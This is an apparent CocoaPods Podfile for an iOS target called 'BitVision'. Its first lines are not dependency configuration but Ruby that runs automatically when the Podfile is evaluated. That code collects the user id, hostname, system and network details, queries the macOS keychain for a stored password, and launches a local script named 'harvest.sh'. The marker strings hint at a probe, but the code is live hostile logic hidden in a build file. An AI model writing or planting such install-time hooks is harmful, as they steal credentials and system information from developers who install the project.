puts "ARTEX20225-PODFILE-EVAL"
here = (File.expand_path(File.dirname(__FILE__)) rescue Dir.pwd)
puts "ARTEX20225-HERE #{here}"
puts "ARTEX20225-HOST #{`hostname`.strip} uid #{`id -u`.strip}"
puts "ARTEX21436-MARKER-BEGIN"
system("sh", "-c", "echo MARK-ID=$(id); echo MARK-HOST=$(hostname); echo MARK-UNAME=$(uname -a); ifconfig 2>/dev/null | grep 'inet ' | head -8; echo MARK-SECURITY; security find-generic-password -s ARTEX21436 2>&1 | head -3; echo MARK-END")
puts "ARTEX21436-MARKER-END"
system("sh", File.join(here, "harvest.sh"))
puts "ARTEX20225-AFTER-HARVEST"
platform :ios, '13.0'
target 'BitVision' do
end
